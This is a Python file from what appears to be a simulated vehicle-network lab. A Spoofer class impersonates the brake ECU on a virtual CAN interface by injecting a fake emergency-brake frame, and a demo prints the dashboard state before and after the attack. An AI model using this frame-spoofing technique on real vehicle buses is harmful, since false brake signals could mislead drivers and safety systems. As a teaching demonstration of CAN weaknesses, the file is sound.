import struct
import time
from ecus.base_ecu import BaseECU
from ecus.brake import BRAKE_ID


class Spoofer(BaseECU):
    """Pretends to be the real Brake ECU by sending fake frames with the same ID."""

    def __init__(self, channel="vcan0"):
        super().__init__("Spoofer", channel)

    def fake_emergency_brake(self):
        """Sends a fake 'full brake + ABS active' message, as if the car braked hard."""
        pressure = 100
        abs_active = 1
        data = struct.pack(">BB", pressure, abs_active)
        print(f"[spoofer] injecting FAKE brake frame: ID=0x{BRAKE_ID:03X} pressure={pressure}% ABS={bool(abs_active)}")
        self.send(BRAKE_ID, data)


def run_spoofing_demo():
    from ecus.dashboard import DashboardECU

    dashboard = DashboardECU()
    dashboard.start()
    time.sleep(0.3)  # let it settle

    print(f"Dashboard BEFORE attack: {dashboard.status_line()}")

    spoofer = Spoofer()
    spoofer.start()
    spoofer.fake_emergency_brake()
    time.sleep(0.3)  # give the Dashboard time to receive it

    print(f"Dashboard AFTER attack:  {dashboard.status_line()}")

    spoofer.stop()
    dashboard.stop()